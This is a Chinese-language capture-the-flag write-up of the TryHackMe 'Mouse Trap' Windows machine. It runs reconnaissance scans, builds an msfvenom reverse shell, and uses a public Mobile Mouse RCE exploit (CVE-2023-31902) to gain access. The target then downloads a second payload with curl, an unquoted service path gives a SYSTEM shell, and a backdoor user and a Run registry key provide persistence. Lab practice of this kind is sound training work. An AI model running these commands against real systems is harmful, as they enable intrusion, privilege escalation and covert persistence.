---
date: 2025-02-28T20:39:22+08:00
title : 'TryHackMe-Mouse Trap'
categories:
  - Target Machine
tags:
  - tryhackme
---

```text
$ nmap -sVC -O 10.10.88.201 -p 135,139,445,3389,5985,9099,9999,35913,47001,49664,49665,49666,49667,49668,49669,49671,49675 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-28 07:41 EST
Nmap scan report for 10.10.88.201
Host is up (0.52s latency).

PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2025-02-28T12:45:13+00:00; -1s from scanner time.
| rdp-ntlm-info:
|   Target_Name: MOUSETRAP
|   NetBIOS_Domain_Name: MOUSETRAP
|   NetBIOS_Computer_Name: MOUSETRAP
|   DNS_Domain_Name: MOUSETRAP
|   DNS_Computer_Name: MOUSETRAP
|   Product_Version: 10.0.17763
|_  System_Time: 2025-02-28T12:44:33+00:00
| ssl-cert: Subject: commonName=MOUSETRAP
| Not valid before: 2024-12-08T13:53:36
|_Not valid after:  2025-06-09T13:53:36
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9099/tcp  open  unknown
| fingerprint-strings:
|   FourOhFourRequest, GetRequest:
|     HTTP/1.0 200 OK
|     Server: Mobile Mouse Server
|     Content-Type: text/html
|     Content-Length: 326
|_    <HTML><HEAD><TITLE>Success!</TITLE><meta name="viewport" content="width=device-width,user-scalable=no" /></HEAD><BODY BGCOLOR=#000000><br><br><p style="font:12pt arial,geneva,sans-serif; text-align:center; color:green; font-weight:bold;" >The server running on "MOUSETRAP" was able to receive your request.</p></BODY></HTML>
9999/tcp  open  abyss?
35913/tcp open  unknown
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  msrpc         Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port9099-TCP:V=7.95%I=7%D=2/28%Time=67C1AF11%P=x86_64-pc-linux-gnu%r(Ge
SF:tRequest,1A7,"HTTP/1\.0\x20200\x20OK\x20\r\nServer:\x20Mobile\x20Mouse\
SF:x20Server\x20\r\nContent-Type:\x20text/html\x20\r\nContent-Length:\x203
SF:26\r\n\r\n<HTML><HEAD><TITLE>Success!</TITLE><meta\x20name=\"viewport\"
SF:\x20content=\"width=device-width,user-scalable=no\"\x20/></HEAD><BODY\x
SF:20BGCOLOR=#000000><br><br><p\x20style=\"font:12pt\x20arial,geneva,sans-
SF:serif;\x20text-align:center;\x20color:green;\x20font-weight:bold;\"\x20
SF:>The\x20server\x20running\x20on\x20\"MOUSETRAP\"\x20was\x20able\x20to\x
SF:20receive\x20your\x20request\.</p></BODY></HTML>\r\n")%r(FourOhFourRequ
SF:est,1A7,"HTTP/1\.0\x20200\x20OK\x20\r\nServer:\x20Mobile\x20Mouse\x20Se
SF:rver\x20\r\nContent-Type:\x20text/html\x20\r\nContent-Length:\x20326\r\
SF:n\r\n<HTML><HEAD><TITLE>Success!</TITLE><meta\x20name=\"viewport\"\x20c
SF:ontent=\"width=device-width,user-scalable=no\"\x20/></HEAD><BODY\x20BGC
SF:OLOR=#000000><br><br><p\x20style=\"font:12pt\x20arial,geneva,sans-serif
SF:;\x20text-align:center;\x20color:green;\x20font-weight:bold;\"\x20>The\
SF:x20server\x20running\x20on\x20\"MOUSETRAP\"\x20was\x20able\x20to\x20rec
SF:eive\x20your\x20request\.</p></BODY></HTML>\r\n");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Microsoft Windows Server 2019 (96%), Microsoft Windows Server 2016 (95%), Microsoft Windows 10 1709 - 21H2 (93%), Microsoft Windows Server 2012 (93%), Windows Server 2019 (93%), Microsoft Windows Vista SP1 (93%), Microsoft Windows 10 (93%), Microsoft Windows 10 1803 (92%), Microsoft Windows 10 1903 (92%), Microsoft Windows 10 21H1 (92%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 4 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2025-02-28T12:44:33
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
```

我们看一眼 9099

```text
$ curl http://10.10.88.201:9099/
<HTML><HEAD><TITLE>Success!</TITLE><meta name="viewport" content="width=device-width,user-scalable=no" /></HEAD><BODY BGCOLOR=#000000><br><br><p style="font:12pt arial,geneva,sans-serif; text-align:center; color:green; font-weight:bold;" >The server running on "MOUSETRAP" was able to receive your request.</p></BODY></HTML>

https://cve.mitre.org/cgi-bin/cvename.cgi?name=2023-31902
https://github.com/blue0x1/mobilemouse-exploit

$ enum4linux-ng -A 10.10.88.201 -C -oY enum-ng.txt
ENUM4LINUX - next generation (v1.3.4)

 ==========================
|    Target Information    |
 ==========================
[*] Target ........... 10.10.88.201
[*] Username ......... ''
[*] Random Username .. 'nukepbbj'
[*] Password ......... ''
[*] Timeout .......... 5 second(s)

 =====================================
|    Listener Scan on 10.10.88.201    |
 =====================================
[*] Checking LDAP
[-] Could not connect to LDAP on 389/tcp: connection refused
[*] Checking LDAPS
[-] Could not connect to LDAPS on 636/tcp: connection refused
[*] Checking SMB
[+] SMB is accessible on 445/tcp
[*] Checking SMB over NetBIOS
[+] SMB over NetBIOS is accessible on 139/tcp

 ===========================================================
|    NetBIOS Names and Workgroup/Domain for 10.10.88.201    |
 ===========================================================
[-] Could not get NetBIOS names information via 'nmblookup': timed out

 =========================================
|    SMB Dialect Check on 10.10.88.201    |
 =========================================
[*] Trying on 445/tcp
[+] Supported dialects and settings:
Supported dialects:
  SMB 1.0: false
  SMB 2.02: true
  SMB 2.1: true
  SMB 3.0: true
  SMB 3.1.1: true
Preferred dialect: SMB 3.0
SMB1 only: false
SMB signing required: false

 ===========================================================
|    Domain Information via SMB session for 10.10.88.201    |
 ===========================================================
[*] Enumerating via unauthenticated SMB session on 445/tcp
[+] Found domain information via SMB
NetBIOS computer name: MOUSETRAP
NetBIOS domain name: ''
DNS domain: MOUSETRAP
FQDN: MOUSETRAP
Derived membership: workgroup member
Derived domain: unknown

 =========================================
|    RPC Session Check on 10.10.88.201    |
 =========================================
[*] Check for null session
[-] Could not establish null session: STATUS_ACCESS_DENIED
[*] Check for random user
[-] Could not establish random user session: STATUS_LOGON_FAILURE
[-] Sessions failed, neither null nor user sessions were possible

 ===============================================
|    OS Information via RPC for 10.10.88.201    |
 ===============================================

$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.4.0.38 LPORT=4444 -f exe > shell.exe
```

这个地方有个 bug 你要把这个 shell.exe 放在本目录下面

```text
$ python3 CVE-2023-31902-v2.py --target mousetrap.thm --file shell.exe --lhost 10.4.0.38
Take The rose...

msf6 exploit(multi/handler) > exploit

[*] Started reverse TCP handler on 10.4.0.38:4445
[*] Command shell session 1 opened (10.4.0.38:4445 -> 10.10.3.197:49955) at 2025-02-28 10:10:41 -0500

C:\Windows\system32>whoami
mousetrap\purpletom

c:\Users\purpletom>type user.txt
THM{Terry_mouse_2_rce}
```

当服务的可执行路径包含空格但未用引号括起来时，Windows 系统中会出现 Unquoted Service Path 漏洞。这种错误配置可能允许我们执行放置在路径上优先

级较高的目录中的恶意文件，从而可能提升权限。

```text
c:\Users\purpletom>.\SharpUp.exe

SharpUp.exe [audit] [check1] [check2]...

    audit   - Specifies whether or not to enable audit mode. If enabled, SharpUp will run vulenrability checks
              regardless if the process is in high integrity or the user is in the local administrator's group.
              If no checks are specified, audit will run all checks. Otherwise, each check following audit will
              be ran.

    check*  - The individual vulnerability check to be ran. Must be one of the following:

              - AlwaysInstallElevated
              - CachedGPPPassword
              - DomainGPPPassword
              - HijackablePaths
              - McAfeeSitelistFiles
              - ModifiableScheduledTaskFile
              - ModifiableServiceBinaries
              - ModifiableServiceRegistryKeys
              - ModifiableServices
              - ProcessDLLHijack
              - RegistryAutoLogons
              - RegistryAutoruns
              - TokenPrivileges
              - UnattendedInstallFiles
              - UnquotedServicePath



    Examples:
        SharpUp.exe audit
            -> Runs all vulnerability checks regardless of integrity level or group membership.

        SharpUp.exe HijackablePaths
            -> Check only if there are modifiable paths in the user's %PATH% variable.

        SharpUp.exe audit HijackablePaths
            -> Check only for modifiable paths in the user's %PATH% regardless of integrity level or group membership.
```

![截图 1](assets/001.png)

```text
c:\Program Files (x86)\Mobile Mouse>curl http://10.4.0.38/shell2.exe -o mouse.exe
curl http://10.4.0.38/shell2.exe -o mouse.exe
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  7168  100  7168    0     0   7168      0  0:00:01  0:00:01 --:--:--  6463
```

我们通过以下命令列出可用服务

```text
c:\Program Files (x86)\Mobile Mouse>wmic service list brief
wmic service list brief
ExitCode  Name                                      ProcessId  StartMode  State    Status
1077      AJRouter                                  0          Manual     Stopped  OK
1077      ALG                                       0          Manual     Stopped  OK
0         AmazonSSMAgent                            4168       Auto       Running  OK
1077      AppIDSvc                                  0          Manual     Stopped  OK
0         Appinfo                                   3916       Manual     Running  OK
1077      AppMgmt                                   0          Manual     Stopped  OK
1077      AppReadiness                              0          Manual     Stopped  OK
1077      AppVClient                                0          Disabled   Stopped  OK
0         AppXSvc                                   1192       Manual     Running  OK
1077      AudioEndpointBuilder                      0          Manual     Stopped  OK
1077      Audiosrv                                  0          Manual     Stopped  OK
0         AWSLiteAgent                              0          Auto       Stopped  OK
1077      AxInstSV                                  0          Disabled   Stopped  OK
0         BFE                                       1676       Auto       Running  OK
1077      BITS                                      0          Manual     Stopped  OK
0         Bonjour Service                           2700       Auto       Running  OK
0         BrokerInfrastructure                      812        Auto       Running  OK
0         Browser                                   2544       Manual     Running  OK
1077      BTAGService                               0          Manual
    Stopped  OK
1077      BthAvctpSvc                               0          Manual     Stopped  OK
1077      bthserv                                   0          Manual     Stopped  OK
0         camsvc                                    0          Manual     Stopped  OK
0         CDPSvc                                    2836       Auto       Running  OK
0         CertPropSvc                               1980       Manual     Running  OK
1077      cfn-hup                                   0          Manual     Stopped  OK
0         ClipSVC                                   3900       Manual     Running  OK
1077      COMSysApp                                 0          Manual     Stopped  OK
0         CoreMessagingRegistrar                    1244       Auto       Running  OK
0         CryptSvc                                  2568       Auto       Running  OK
1077      CscService                                0          Disabled   Stopped  OK
0         DcomLaunch                                812        Auto       Running  OK
0         defragsvc                                 2200       Manual     Running  OK
1077      DeviceAssociationService                  0          Manual     Stopped  OK
0         DeviceInstall                             0          Manual     Stopped  OK
1077      DevQueryBroker                            0          Manual     Stopped  OK
0         Dhcp                                      1472       Auto       Running  OK
1077      diagnosticshub.standardcollector.service  0          Manual     Stopped  OK
1077      DiagTrack                                 0          Disabled   Stopped  OK
1077      DmEnrollmentSvc                           0          Manual     Stopped  OK
1077      dmwappushservice                          0          Disabled   Stopped  OK
0         Dnscache                                  1464       Auto       Running  OK
0         DoSvc                                     1988       Auto       Running  OK
1077      dot3svc                                   0          Manual     Stopped  OK
0         DPS                                       5776       Auto       Running  OK
0         DsmSvc                                    1152       Manual     Running  OK
0         DsSvc                                     3144       Manual     Running  OK
1077      Eaphost                                   0          Manual     Stopped  OK
1077      EFS                                       0          Manual     Stopped  OK
1077      embeddedmode                              0          Manual     Stopped  OK
1077      EntAppSvc                                 0          Manual     Stopped  OK
0         EventLog                                  1276       Auto       Running  OK
0         EventSystem                               1268       Auto       Running  OK
1077      fdPHost                                   0          Manual     Stopped  OK
1077      FDResPub                                  0          Manual     Stopped  OK
0         FontCache                                 1592       Auto       Running  OK
1077      FontCache3.0.0.0                          0          Manual     Stopped  OK
1077      FrameServer                               0          Manual     Stopped  OK
0         gpsvc                                     1108       Auto       Running  OK
1077      GraphicsPerfSvc                           0          Disabled   Stopped  OK
1077      hidserv                                   0          Manual     Stopped  OK
1077      HvHost                                    0          Manual     Stopped  OK
1077      icssvc                                    0          Disabled   Stopped  OK
0         IKEEXT                                    2316       Auto       Running  OK
1077      InstallService                            0          Manual     Stopped  OK
0         iphlpsvc                                  2932       Auto       Running  OK
0         KeyIso                                    608        Manual     Running  OK
1077      KPSSVC                                    0          Manual     Stopped  OK
1077      KtmRm                                     0          Manual     Stopped  OK
0         LanmanServer                              2400       Auto       Running  OK
0         LanmanWorkstation                         1936       Auto       Running  OK
1077      lfsvc                                     0          Disabled   Stopped  OK
0         LicenseManager                            6104       Manual     Running  OK
1077      lltdsvc                                   0          Disabled   Stopped  OK
0         lmhosts                                   1252       Manual     Running  OK
0         LSM                                       904        Unknown    Running  UNKNOWN
1077      MapsBroker                                0          Disabled   Stopped  OK
1077      Mobile Mouse Service                      0          Manual     Stopped  OK
0         mpssvc                                    1676       Auto       Running  OK
0         MSDTC                                     5824       Auto       Running  OK
1077      MSiSCSI                                   0          Manual     Stopped  OK
1077      msiserver                                 0          Manual     Stopped  OK
0         NcaSvc                                    0          Manual     Stopped  OK
0         NcbService                                316        Manual     Running  OK
1077      Netlogon                                  0          Manual     Stopped  OK
1077      Netman                                    0          Manual     Stopped  OK
0         netprofm                                  2040       Manual     Running  OK
0         NetSetupSvc                               0          Unknown    Stopped  UNKNOWN
1077      NetTcpPortSharing                         0          Disabled   Stopped  OK
1077      NgcCtnrSvc                                0          Manual     Stopped  OK
1077      NgcSvc                                    0          Manual     Stopped  OK
0         NlaSvc                                    1692       Auto       Running  OK
0         nsi                                       1444       Auto       Running  OK
0         PcaSvc                                    2940       Manual     Running  OK
1077      PerfHost                                  0          Manual     Stopped  OK
1077      PhoneSvc                                  0          Disabled   Stopped  OK
1077      pla                                       0          Manual     Stopped  OK
0         PlugPlay                                  728        Manual     Running  OK
0         PolicyAgent                               2304       Manual     Running  OK
0         Power                                     812        Auto       Running  OK
1077      PrintNotify                               0          Manual     Stopped  OK
0         ProfSvc                                   1092       Auto       Running  OK
1077      PushToInstall                             0          Disabled   Stopped  OK
1077      QWAVE                                     0          Manual     Stopped  OK
1077      RasAuto                                   0          Manual     Stopped  OK
0         RasMan                                    3192       Auto       Running  OK
1077      RemoteAccess                              0          Disabled   Stopped  OK
0         RemoteRegistry                            0          Auto       Stopped  OK
1077      RmSvc                                     0          Disabled   Stopped  OK
0         RpcEptMapper                              860        Auto       Running  OK
1077      RpcLocator                                0          Manual     Stopped  OK
0         RpcSs                                     860        Auto       Running  OK
1077      RSoPProv                                  0          Manual     Stopped  OK
1077      sacsvr                                    0          Manual     Stopped  OK
0         SamSs                                     608        Auto       Running  OK
1077      SCardSvr                                  0          Manual     Stopped  OK
1077      ScDeviceEnum                              0          Disabled   Stopped  OK
0         Schedule                                  1212       Auto       Running  OK
1077      SCPolicySvc                               0          Manual     Stopped  OK
1077      seclogon                                  0          Manual     Stopped  OK
1077      SecurityHealthService                     0          Manual     Stopped  OK
1077      SEMgrSvc                                  0          Disabled   Stopped  OK
0         SENS                                      1388       Auto       Running  OK
1077      Sense                                     0          Manual     Stopped  OK
1077      SensorDataService                         0          Disabled   Stopped  OK
1077      SensorService                             0          Manual     Stopped  OK
1077      SensrSvc                                  0          Manual     Stopped  OK
0         SessionEnv                                2052       Manual     Running  OK
1077      SgrmBroker                                0          Manual     Stopped  OK
1077      SharedAccess                              0          Disabled   Stopped  OK
0         ShellHWDetection                          1536       Auto       Running  OK
1077      shpamsvc                                  0          Disabled   Stopped  OK
1077      smphost                                   0          Manual     Stopped  OK
1077      SNMPTRAP                                  0          Manual     Stopped  OK
0         Spooler                                   2476       Auto       Running  OK
0         sppsvc                                    0          Auto       Stopped  OK
1077      SSDPSRV                                   0          Disabled   Stopped  OK
1077      ssh-agent                                 0          Disabled   Stopped  OK
0         SstpSvc                                   2652       Manual     Running  OK
0         StateRepository                           5016       Manual     Running  OK
1077      stisvc                                    0          Manual     Stopped  OK
1077      StorSvc                                   0          Manual     Stopped  OK
1077      svsvc                                     0          Manual     Stopped  OK
1077      swprv                                     0          Manual     Stopped  OK
0         SysMain                                   2680       Auto       Running  OK
0         Sysmon                                    2920       Auto       Running  OK
0         SystemEventsBroker                        812        Auto       Running  OK
0         TabletInputService                        780        Manual     Running  OK
1077      tapisrv                                   0          Manual     Stopped  OK
0         TermService                               312        Manual     Running  OK
0         Themes                                    1100       Auto       Running  OK
1077      TieringEngineService                      0          Manual     Stopped  OK
0         TimeBrokerSvc                             1260       Manual     Running  OK
0         TokenBroker                               1932       Manual     Running  OK
0         TrkWks                                    2752       Auto       Running  OK
0         TrustedInstaller                          5612       Manual     Running  OK
1077      tzautoupdate                              0          Disabled   Stopped  OK
0         UALSVC                                    5956       Auto       Running  OK
1077      UevAgentService                           0          Disabled   Stopped  OK
0         UmRdpService                              1684       Manual     Running  OK
1077      upnphost                                  0          Disabled   Stopped  OK
0         UserManager                               1864       Auto       Running  OK
0         UsoSvc                                    5500       Auto       Running  OK
1077      VaultSvc                                  0          Manual     Stopped  OK
1077      vds                                       0          Manual     Stopped  OK
1077      vmicguestinterface                        0          Manual     Stopped  OK
1077      vmicheartbeat                             0          Manual     Stopped  OK
1077      vmickvpexchange                           0          Manual     Stopped  OK
1077      vmicrdv                                   0          Manual     Stopped  OK
1077      vmicshutdown                              0          Manual     Stopped  OK
1077      vmictimesync                              0          Manual     Stopped  OK
1077      vmicvmsession                             0          Manual     Stopped  OK
1077      vmicvss                                   0          Manual     Stopped  OK
1077      VSS                                       0          Manual     Stopped  OK
0         W32Time                                   2768       Auto       Running  OK
0         WaaSMedicSvc                              0          Manual     Stopped  OK
1077      WalletService                             0          Disabled   Stopped  OK
1077      WarpJITSvc                                0          Manual     Stopped  OK
1077      WbioSrvc                                  0          Manual     Stopped  OK
0         Wcmsvc                                    1480       Auto       Running  OK
1077      WdiServiceHost                            0          Manual     Stopped  OK
1077      WdiSystemHost                             0          Manual     Stopped  OK
1077      WdNisSvc                                  0          Manual     Stopped  OK
1077      Wecsvc                                    0          Manual     Stopped  OK
1077      WEPHOSTSVC                                0          Manual     Stopped  OK
1077      wercplsupport                             0          Manual     Stopped  OK
1077      WerSvc                                    0          Manual     Stopped  OK
1077      WiaRpc                                    0          Manual     Stopped  OK
0         WinDefend                                 3012       Auto       Running  OK
0         WinHttpAutoProxySvc                       1796       Manual     Running  OK
0         Winmgmt                                   2584       Auto       Running  OK
0         WinRM                                     2796       Auto       Running  OK
1077      wisvc                                     0          Disabled   Stopped  OK
0         wlidsvc                                   0          Manual     Stopped  OK
1077      wmiApSrv                                  0          Manual     Stopped  OK
1077      WMPNetworkSvc                             0          Manual     Stopped  OK
0         WPDBusEnum                                0          Manual     Stopped  OK
0         WpnService                                2804       Auto       Running  OK
1077      WSearch                                   0          Disabled   Stopped  OK
0         wuauserv                                  3288       Manual     Running  OK
1077      CaptureService_ac81a                      0          Manual     Stopped  OK
1077      cbdhsvc_ac81a                             0          Manual     Stopped  OK
0         CDPUserSvc_ac81a                          388        Auto       Running  OK
1077      ConsentUxUserSvc_ac81a                    0          Manual     Stopped  OK
1077      DevicePickerUserSvc_ac81a                 0          Disabled   Stopped  OK
1077      DevicesFlowUserSvc_ac81a                  0          Manual     Stopped  OK
1077      PimIndexMaintenanceSvc_ac81a              0          Manual     Stopped  OK
1077      PrintWorkflowUserSvc_ac81a                0          Manual     Stopped  OK
1077      UnistoreSvc_ac81a                         0          Manual     Stopped  OK
1077      UserDataSvc_ac81a                         0          Manual     Stopped  OK
0         WpnUserService_ac81a                      1124       Auto       Running  OK

c:\Program Files (x86)\Mobile Mouse>dir
 Volume in drive C has no label.
 Volume Serial Number is A8A4-C362

 Directory of c:\Program Files (x86)\Mobile Mouse

02/28/2025  03:34 PM    <DIR>          .
02/28/2025  03:34 PM    <DIR>          ..
04/22/2015  04:57 PM            26,624 CoreAudioApi.dll
07/19/2014  08:16 PM            23,416 Desktop Watcher.exe
08/18/2021  09:15 PM            44,544 Fleck.dll
07/16/2014  03:56 PM            33,824 HelperService.exe
05/13/2015  05:20 PM            36,864 Interop.Bonjour.dll
09/28/2014  12:06 PM            81,920 Interop.iTunesLib.dll
06/24/2014  02:52 PM            49,152 Interop.IWshRuntimeLibrary.dll
06/24/2014  02:52 PM            14,848 Interop.MSScriptControl.dll
06/24/2014  02:52 PM           339,968 Interop.WMPLib.dll
06/17/2022  12:44 PM         1,605,664 Mobile Mouse.exe
07/04/2024  10:58 AM    <DIR>          Mouse Utilities
02/28/2025  03:34 PM             7,168 mouse.exe
07/30/2014  02:36 PM           407,776 Newtonsoft.Json.dll
07/01/2020  05:39 PM           121,856 QRCoder.dll
07/16/2014  12:38 PM            12,288 Shared.dll
02/28/2025  03:31 PM             7,168 shell2.exe
09/29/2014  10:45 PM            22,016 SpotifyAPI.dll
03/02/2015  05:54 PM            52,600 UIHelperDesktop.exe
03/02/2015  05:45 PM            59,424 UIHelperSecure.exe
07/09/2014  07:35 PM            20,992 WinApi.dll
02/26/2020  05:20 PM            25,088 ZeroconfService.dll
              20 File(s)      2,993,200 bytes
               3 Dir(s)  14,441,336,832 bytes free

c:\Program Files (x86)\Mobile Mouse>net start "Mobile Mouse Service"
net start "Mobile Mouse Service"

msf6 exploit(multi/handler) > exploit

[*] Started reverse TCP handler on 10.4.0.38:4446
[*] Command shell session 1 opened (10.4.0.38:4446 -> 10.10.120.34:49817) at 2025-02-28 10:35:58 -0500


Shell Banner:
Microsoft Windows [Version 10.0.17763.1821]
-----


C:\Windows\system32>whoami
nt authority\system

c:\Users\Administrator\Desktop>type root.txt
THM{Terry_1s_th3_4dm1n_n0w}
```

接下来要做的是通过将键添加到值并添加 user 来应用持久性。

```text
c:\Users\Administrator\Desktop>net user terry 12asdf$123 /add
net user terry 12asdf$123 /add
The command completed successfully.

c:\Users\Administrator\Desktop>reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v shell /t REG_SZ /d "C:\Windows\Temp\shell.exe"
reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v shell /t REG_SZ /d "C:\Windows\Temp\shell.exe"
The operation completed successfully

c:\Users\Administrator\Desktop>.\checker.exe
Flag: THM{Mouse_Trouble_#4344#}
```
